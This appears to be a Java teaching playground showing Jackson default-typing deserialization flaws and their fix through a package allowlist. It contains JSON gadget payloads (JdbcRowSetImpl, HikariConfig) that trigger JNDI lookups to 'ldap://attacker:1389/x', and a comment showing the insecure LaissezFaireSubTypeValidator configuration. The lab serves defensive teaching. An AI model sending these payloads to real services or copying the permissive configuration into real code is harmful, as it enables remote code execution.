import visual.VisualDeserialization;

public class Playground {
    public static void main(String[] args) {
        VisualDeserialization lab = VisualDeserialization.lab();

        // final class Order { String id; Object details; }
        // mapper.activateDefaultTyping(LaissezFaireSubTypeValidator.instance,
        //                              ObjectMapper.DefaultTyping.NON_FINAL);
        // Now an Object property carries a class name chosen by the JSON.
        lab.jacksonDefaultTyping();

        // A normal client.
        lab.readJson("{\"id\":\"A-1\",\"details\":[\"com.shop.CardPayment\","
                + "{\"number\":\"4111\",\"holder\":\"Ann\"}]}");

        // A well-known gadget: blocked by jackson-databind's built-in denylist.
        lab.readJson("{\"id\":\"A-2\",\"details\":[\"com.sun.rowset.JdbcRowSetImpl\","
                + "{\"dataSourceName\":\"ldap://attacker:1389/x\",\"autoCommit\":true}]}");

        // A gadget the denylist did not know yet (added after CVE-2019-14540):
        // its setter performs a JNDI lookup to the attacker's server.
        lab.readJson("{\"id\":\"A-3\",\"details\":[\"com.zaxxer.hikari.HikariConfig\","
                + "{\"metricRegistry\":\"ldap://attacker:1389/x\"}]}");

        // The fix: a validator that allowlists your own package.
        lab.jacksonDefaultTyping("com.shop.");
        lab.readJson("{\"id\":\"A-4\",\"details\":[\"com.zaxxer.hikari.HikariConfig\","
                + "{\"metricRegistry\":\"ldap://attacker:1389/x\"}]}");
        lab.readJson("{\"id\":\"A-5\",\"details\":[\"com.shop.CardPayment\",{\"number\":\"5500\"}]}");

        lab.report();
    }
}
